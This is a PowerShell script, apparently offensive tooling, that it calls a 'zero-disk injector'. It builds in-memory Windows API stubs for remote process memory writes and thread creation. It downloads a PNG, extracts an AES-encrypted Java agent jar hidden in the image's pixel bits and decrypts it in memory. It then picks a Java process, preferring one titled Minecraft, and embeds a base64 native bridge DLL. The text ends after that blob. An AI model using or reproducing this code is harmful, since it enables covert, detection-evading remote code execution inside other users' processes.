#requires -Version 5.1
<#
  Inject-Pure.ps1 - the whole zero-disk injector in PowerShell.

  No exe, no Add-Type, no temp files. P/Invoke stubs are built in memory with
  System.Reflection.Emit (DefinePInvokeMethod + PreserveSig), the bridge PE is
  mapped with VirtualAllocEx/WriteProcessMemory, and the agent jar is read out
  of the PNG's RGB LSBs and decrypted in memory.

  Usage:
    .\Inject-Pure.ps1 -Url https://host/x.png
    .\Inject-Pure.ps1 -Url .\build\payload.png -TargetPid 1234

  Blobs default to ..\build (bridge.dll + classes). Pass -Bridge/-Shim/-MemJar
  to override.
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [string]$Url,

    [Alias('Pid')]
    [int]$TargetPid = 0,

    [string]$Bridge = '',
    [string]$Shim = '',
    [string]$MemJar = '',

    [string]$Options = 'nofile=1;fileless=1',
    [int]$TimeoutSec = 120,
    [switch]$DryRun
)

$ErrorActionPreference = 'Stop'
if ([IntPtr]::Size -ne 8) { throw "64-bit PowerShell required" }

$here = $PSScriptRoot
if (-not $Bridge -and $here) { $Bridge = Join-Path $here '..\build\bridge.dll' }
if (-not $Shim   -and $here) { $Shim   = Join-Path $here '..\build\classes\fileless\JvmtiInstrumentation.class' }
if (-not $MemJar -and $here) { $MemJar = Join-Path $here '..\build\classes\fileless\MemJar.class' }

# ---------------------------------------------------------------------------
# in-memory P/Invoke
# ---------------------------------------------------------------------------
function New-NativeApi {
    $an = New-Object System.Reflection.AssemblyName('fl.native')
    $ab = [System.Reflection.Emit.AssemblyBuilder]::DefineDynamicAssembly(
        $an, [System.Reflection.Emit.AssemblyBuilderAccess]::Run)
    $mb = $ab.DefineDynamicModule('fl.native')
    $tb = $mb.DefineType('FlNative',
        [System.Reflection.TypeAttributes]::Public -bor
        [System.Reflection.TypeAttributes]::Abstract -bor
        [System.Reflection.TypeAttributes]::Sealed)

    $attrs = [System.Reflection.MethodAttributes]::Public -bor
             [System.Reflection.MethodAttributes]::Static -bor
             [System.Reflection.MethodAttributes]::PinvokeImpl
    $cc = [System.Reflection.CallingConventions]::Standard
    $wc = [System.Runtime.InteropServices.CallingConvention]::Winapi
    $ansi = [System.Runtime.InteropServices.CharSet]::Ansi

    $defs = @(
        @('GetModuleHandleA', 'kernel32.dll', [IntPtr], @([string])),
        @('LoadLibraryA',     'kernel32.dll', [IntPtr], @([string])),
        @('GetProcAddress',   'kernel32.dll', [IntPtr], @([IntPtr], [string])),
        @('GetProcAddressOrdinal', 'kernel32.dll', [IntPtr], @([IntPtr], [IntPtr])),
        @('OpenProcess',      'kernel32.dll', [IntPtr], @([uint32], [bool], [uint32])),
        @('VirtualAllocEx',   'kernel32.dll', [IntPtr], @([IntPtr], [IntPtr], [uint64], [uint32], [uint32])),
        @('VirtualFreeEx',    'kernel32.dll', [bool],   @([IntPtr], [IntPtr], [uint64], [uint32])),
        @('WriteProcessMemory', 'kernel32.dll', [bool], @([IntPtr], [IntPtr], [IntPtr], [uint64], [IntPtr])),
        @('ReadProcessMemory',  'kernel32.dll', [bool], @([IntPtr], [IntPtr], [IntPtr], [uint64], [IntPtr])),
        @('VirtualProtectEx', 'kernel32.dll', [bool],   @([IntPtr], [IntPtr], [uint64], [uint32], [IntPtr])),
        @('CreateRemoteThread', 'kernel32.dll', [IntPtr], @([IntPtr], [IntPtr], [uint64], [IntPtr], [IntPtr], [uint32], [IntPtr])),
        @('WaitForSingleObject', 'kernel32.dll', [uint32], @([IntPtr], [uint32])),
        @('CloseHandle',      'kernel32.dll', [bool],   @([IntPtr])),
        @('GetLastError',     'kernel32.dll', [uint32], @())
    )

    foreach ($d in $defs) {
        $name = $d[0]
        $entry = $name
        if ($name -eq 'GetProcAddressOrdinal') { $entry = 'GetProcAddress' }
        $m = $tb.DefinePInvokeMethod($name, $d[1], $entry, $attrs, $cc, $d[2], [Type[]]$d[3], $wc, $ansi)
        # Without PreserveSig the runtime emits a managed stub that returns
        # default values instead of calling the export.
        $m.SetImplementationFlags([System.Reflection.MethodImplAttributes]::PreserveSig)
    }

    return $tb.CreateType()
}

$script:nat = New-NativeApi
$script:methods = @{}
function N([string]$name, [object[]]$a) {
    if (-not $script:methods.ContainsKey($name)) {
        $script:methods[$name] = $script:nat.GetMethod($name)
    }
    return $script:methods[$name].Invoke($null, $a)
}
function LastError { return [uint32](N 'GetLastError' @()) }

# ---------------------------------------------------------------------------
# fetch + stego decode (same format as PngStego.java)
# ---------------------------------------------------------------------------
Add-Type -AssemblyName System.Drawing
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$key = [byte[]](0..31)

if ($Url -match '^https?://') {
    $png = (New-Object Net.WebClient).DownloadData($Url)
} else {
    $png = [IO.File]::ReadAllBytes((Resolve-Path $Url).Path)
}
if (-not $png -or $png.Length -lt 64) { throw "empty PNG" }

$ms = New-Object IO.MemoryStream(, $png)
$bmp = [Drawing.Bitmap]::FromStream($ms)
$w = $bmp.Width; $h = $bmp.Height
$rect = New-Object Drawing.Rectangle 0, 0, $w, $h
$lock = $bmp.LockBits($rect, [Drawing.Imaging.ImageLockMode]::ReadOnly,
                      [Drawing.Imaging.PixelFormat]::Format32bppArgb)
$stride = [Math]::Abs($lock.Stride)
$pixels = New-Object byte[] ($stride * $h)
[Runtime.InteropServices.Marshal]::Copy($lock.Scan0, $pixels, 0, $pixels.Length)
$bmp.UnlockBits($lock); $bmp.Dispose(); $ms.Dispose()

if (($w * $h * 3) -lt (25 + 32) * 8) { throw "image too small" }

$script:bit = 0
function Read-Bits([int]$count) {
    $out = New-Object byte[] $count
    $bit = $script:bit
    for ($i = 0; $i -lt $count; $i++) {
        $v = 0
        for ($b = 0; $b -lt 8; $b++) {
            $pixel   = [int][Math]::Floor($bit / 3)
            $channel = $bit % 3
            $shift   = 16 - ($channel * 8)
            $px = [BitConverter]::ToInt32($pixels, $pixel * 4)
            $v = ($v -shl 1) -bor (($px -shr $shift) -band 1)
            $bit++
        }
        $out[$i] = [byte]$v
    }
    $script:bit = $bit
    return , $out
}

$header = Read-Bits 25
if ($header[0] -ne 0x4A -or $header[1] -ne 0x41 -or $header[2] -ne 0x52 -or $header[3] -ne 0x32) {
    throw "no JAR2 payload"
}
if ($header[4] -ne 0x03) { throw "unsupported flags" }
$iv = [byte[]]$header[5..20]
$cipherLen = ([int]$header[21] -shl 24) -bor ([int]$header[22] -shl 16) -bor
             ([int]$header[23] -shl 8) -bor [int]$header[24]
if ($cipherLen -le 0 -or $cipherLen -gt 64MB) { throw "bad cipher length" }
if ((25 + $cipherLen + 32) * 8 -gt ($w * $h * 3)) { throw "payload exceeds image" }

$cipher = Read-Bits $cipherLen
$tag    = Read-Bits 32
$signed = New-Object byte[] (25 + $cipherLen)
[Array]::Copy($header, 0, $signed, 0, 25)
[Array]::Copy($cipher, 0, $signed, 25, $cipherLen)

$hmac = New-Object Security.Cryptography.HMACSHA256 -ArgumentList (, $key)
$calc = $hmac.ComputeHash($signed)
$diff = 0
for ($i = 0; $i -lt 32; $i++) { $diff = $diff -bor ($calc[$i] -bxor $tag[$i]) }
if ($diff -ne 0) { throw "HMAC mismatch" }

$aes = [Security.Cryptography.Aes]::Create()
$aes.Mode = 'CBC'; $aes.Padding = 'PKCS7'; $aes.Key = $key; $aes.IV = $iv
$jar = $aes.CreateDecryptor().TransformFinalBlock($cipher, 0, $cipher.Length)
if (-not $jar -or $jar.Length -lt 22) { throw "decrypt produced no jar" }
Write-Host ("jar   {0} bytes (in memory)" -f $jar.Length)

if ($DryRun) {
    $sha = [Security.Cryptography.SHA256]::Create().ComputeHash($jar)
    Write-Host ("sha256 " + ([BitConverter]::ToString($sha).Replace('-', '').ToLowerInvariant()))
    $global:LASTEXITCODE = 0
    return
}

# ---------------------------------------------------------------------------
# target process
# ---------------------------------------------------------------------------
if ($TargetPid -le 0) {
    $proc = Get-Process -Name javaw, java -ErrorAction SilentlyContinue |
            Where-Object { $_.MainWindowTitle -match 'Minecraft' } |
            Select-Object -First 1
    if (-not $proc) {
        $proc = Get-Process -Name javaw, java -ErrorAction SilentlyContinue |
                Sort-Object WorkingSet64 -Descending | Select-Object -First 1
    }
    if (-not $proc) { throw "no java/javaw found; pass -TargetPid" }
    $TargetPid = $proc.Id
}
Write-Host "pid   $TargetPid"

$bridgeBytes = [Convert]::FromBase64String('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AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAcCgAAAAAAAB+KAAAAAAAAJIoAAAAAAAAYCgAAAAAAAAAAAAAAAAAAAAAAAAAAAAA2CAAgAEAAADoIACAAQAAAAAQAIABAAAAGCEAgAEAAAAwIQCAAQAAANAQAIABAAAAYCEAgAEAAAB4IQCAAQAAACARAIABAAAAkCEAgAEAAACoIQCAAQAAAPARAIABAAAAwCEAgAEAAADYIQCAAQAAADASAIABAAAA8CEAgAEAAAAIIgCAAQAAAHATAIABAAAAOCIAgAEAAABIIgCAAQAAAEAUAIABAAAAbkFkZFRyYW5zZm9ybWVyAChMamF2YS9sYW5nL2luc3RydW1lbnQvQ2xhc3NGaWxlVHJhbnNmb3JtZXI7WilWAG5SZW1vdmVUcmFuc2Zvcm1lcgAAAAAAAChMamF2YS9sYW5nL2luc3RydW1lbnQvQ2xhc3NGaWxlVHJhbnNmb3JtZXI7KVoAAG5HZXRBbGxMb2FkZWRDbGFzc2VzAAAAACgpW0xqYXZhL2xhbmcvQ2xhc3M7AAAAAG5Jc01vZGlmaWFibGVDbGFzcwAAAAAAAChMamF2YS9sYW5nL0NsYXNzOylaAAAAAG5SZXRyYW5zZm9ybUNsYXNzZXMAAAAAAChbTGphdmEvbGFuZy9DbGFzczspVgAAAG5HZXRJbml0aWF0ZWRDbGFzc2VzAAAAAChMamF2YS9sYW5nL0NsYXNzTG9hZGVyOylbTGphdmEvbGFuZy9DbGFzczsAAAAAAG5HZXRPYmplY3RTaXplAAAoTGphdmEvbGFuZy9PYmplY3Q7KUoAAAAoTGphdmEvbGFuZy9DbGFzc0xvYWRlcjtMamF2YS9sYW5nL1N0cmluZztMamF2YS9sYW5nL0NsYXNzO0xqYXZhL3NlY3VyaXR5L1Byb3RlY3Rpb25Eb21haW47W0IpW0IAAAAAAAAAAHRyYW5zZm9ybQAAAAAAAABqYXZhL2xhbmcvQ2xhc3MAamF2YS9sYW5nL2luc3RydW1lbnQvVW5tb2RpZmlhYmxlQ2xhc3NFeGNlcHRpb24AanZtdGkgUmV0cmFuc2Zvcm1DbGFzc2VzIGZhaWxlZABqdm0uZGxsAEpOSV9HZXRDcmVhdGVkSmF2YVZNcwAAAGZpbGVsZXNzL01lbUphcgBqYXZhL2xhbmcvQ2xhc3NMb2FkZXIAAAAoKUxqYXZhL2xhbmcvQ2xhc3NMb2FkZXI7AAAAAAAAAGdldFBsYXRmb3JtQ2xhc3NMb2FkZXIAAChbQkxqYXZhL2xhbmcvQ2xhc3NMb2FkZXI7KVYAAAAAPGluaXQ+AAAoTGphdmEvbGFuZy9TdHJpbmc7WkxqYXZhL2xhbmcvQ2xhc3NMb2FkZXI7KUxqYXZhL2xhbmcvQ2xhc3M7AAAAZm9yTmFtZQBub2RsbC5sb2FkZXIuaW1wbC5BZ2VudEltcGwAAAAAAGZpbGVsZXNzL0p2bXRpSW5zdHJ1bWVudGF0aW9uAAAAKClWAAAAAAAoTGphdmEvbGFuZy9TdHJpbmc7TGphdmEvbGFuZy9pbnN0cnVtZW50L0luc3RydW1lbnRhdGlvbjspTGphdmEvbGFuZy9PYmplY3Q7AAAAAHN0YXJ0AAAATGphdmEvbGFuZy9TdHJpbmc7AAAAAAAAbGFzdFN0YXR1cwAAAAAAAHB6FGsAAAAADQAAAPwAAAAgJQAAIBcAABgAAAAAgACAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAqwwAAC50ZXh0JG1uAAAAAAAgAAAwAAAALmlkYXRhJDUAAAAAMCAAANgEAAAucmRhdGEAAAglAAAYAAAALnJkYXRhJHZvbHRtZAAAACAlAAD8AAAALnJkYXRhJHp6emRiZwAAABwmAACkAQAALnhkYXRhAADAJwAATAAAAC5lZGF0YQAADCgAABQAAAAuaWRhdGEkMgAAAAAgKAAAGAAAAC5pZGF0YSQzAAAAADgoAAAoAAAALmlkYXRhJDQAAAAAYCgAAFIAAAAuaWRhdGEkNgAAAAAAMAAAGQAAAC5ic3MAAAAAAEAAAFABAAAucGRhdGEAAAEOAQAOQgAAARYEABaSEsAQcA8wIQUCAAVkDwAAFQAANRUAACQmAAAhDAQADOQJAABkDwAAFQAANRUAACQmAAAhCgQACvQIAAVUDgBiFQAAuRUAAEQmAAAhAAAAYhUAALkVAABEJgAAIQAAAAAVAAA1FQAAJCYAAAENBQANNDAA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')
